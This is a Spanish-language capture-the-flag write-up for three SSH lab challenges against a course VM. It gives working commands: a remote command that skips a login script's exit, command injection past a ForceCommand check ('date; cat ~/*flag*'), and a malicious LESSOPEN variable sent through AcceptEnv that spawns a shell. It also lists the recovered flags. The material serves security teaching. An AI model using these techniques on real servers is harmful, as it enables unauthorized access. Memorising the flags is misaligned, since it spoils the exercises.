# F2 - Into the Box

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Esta categoría no está en el repo de referencia (NicoDeGiacomo/SEGINF-CHALLENGES) — se arma
> acá a medida que la resolvemos en vivo. Todo necesita la VM levantada (`10.168.192.7`).
>
> 📍 **Todo esto corre en Kali** salvo que se indique lo contrario.

---

## 1. Unauthorized

**Flag: `seclab{you m4y SurPrISE hOw M4NY TIMEs 7hi5 7rIvI4L TrICK W0rKs}`**

📍 **Kali, en `~/Descargas`.** La clave que da seclab se llama `alice_ecdsa` pero el contenido
es en realidad `ssh-ed25519` (el nombre del archivo no importa, `ssh` detecta el tipo solo).

```bash
chmod 0600 alice_ecdsa
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7
```

Al conectar tira un banner de "Unauthorized" y corta la conexión (`Connection to ... closed`)
antes de darte una shell. Ese cartel+exit suele estar en un script que solo corre al abrir una
shell **interactiva** de login (tipo `.bash_profile`/`.bashrc` con un `exit` al final) — no en el
login en sí. Pedile a SSH que ejecute un comando directo en vez de una shell interactiva, y ese
script ni se llega a correr:

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "whoami && ls -la ~"
```

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "cat ~/*flag* 2>/dev/null"
```

> Si el `Connection refused` aparece antes de llegar al banner, es que el scenario de seclab no
> está "running" todavía — hay que iniciarlo desde la página (no alcanza con tener el passcode).

---

## 2. The Force be with You

**Flag: `seclab{tHis IS 4 Pr3mI3r Of a command injection, mOre CHaLLENGes Ar3 c0MiNg}`**

📍 **Kali, en `~/Descargas`.** `eve` configuró su SSH del lado del server con `ForceCommand`
apuntando a un script propio: cualquier comando que mandes por SSH se ignora y en su lugar corre
ese script, que solo deja pasar si le pedís exactamente `date`. La idea es que el script valida
el comando con algo tipo `[[ $SSH_ORIGINAL_COMMAND == date* ]]` y después lo ejecuta tal cual
(sin sanitizar) — si el comando empieza con `date` pero tiene un separador de shell después
(`;`, `&&`, `|`), el script lo deja pasar y el segundo comando también se ejecuta:

```bash
chmod 0600 eve_ecdsa
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; ls -la ~"
```

Con eso viendo el home, sacar el flag:

```bash
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; cat ~/*flag* 2>/dev/null"
```

> Si `date; ...` no cuela, probar otros separadores de shell en el mismo lugar: `date && ...`,
> `date | ...`, o con substitución de comando tipo `` date `cat ~/flag` ``/`date $(cat ~/flag)`.

---

## 3. You Accept Too Much

📍 **Kali, en `~/Descargas`** (necesitás la clave `bob_ecdsa` que da seclab para este ejercicio).

El server tiene `AcceptEnv LESS*` en su `sshd_config`: eso le dice a sshd que acepte del cliente
cualquier variable de entorno que empiece con `LESS` (`LESSOPEN`, `LESSCLOSE`, `LESSPIPE`) y la
meta en el entorno de la sesión de login. El problema es que `LESSOPEN`/`LESSCLOSE` **son
comandos** — `less` los ejecuta como preprocesador/postprocesador de cualquier archivo que abra.
Si en algún momento de la sesión de bob (manual o automático, por ejemplo un script de bienvenida
que hace `less motd.txt`) se invoca `less`, lo que pusiste en `LESSOPEN` corre como shell.

Por default `ssh` NO manda esas variables aunque el server las acepte — hay que pedírselo
explícitamente con `SendEnv`:

```bash
chmod 0600 bob_ecdsa
export LESSOPEN='|/bin/sh -c "id; cat ~/*flag* 2>/dev/null; cat /home/*/*flag* 2>/dev/null" #%s'
export LESSCLOSE='/bin/true'
ssh -p 2331 -i bob_ecdsa -o SendEnv="LESSOPEN LESSCLOSE LESSPIPE" bob@10.168.192.7
```

Si al conectar no pasa nada solo (es decir, nadie invoca `less` automáticamente al loguear),
disparalo vos mismo contra cualquier archivo ya en esa misma sesión:

```bash
less /etc/hostname
# el flag (o lo que haya hecho el payload) va a aparecer en la salida de less o antes de que abra
```

> El payload de `LESSOPEN` de arriba solo lee flags conocidos; si no aparece nada, cambiarlo por
> algo más agresivo tipo `'|/bin/sh -c "bash -i >&2" #%s'` para intentar una shell interactiva, o
> `'|/bin/sh -c "id > /tmp/poc; cat /tmp/poc" #%s'` para confirmar primero que el comando corre
> antes de ir por el flag.
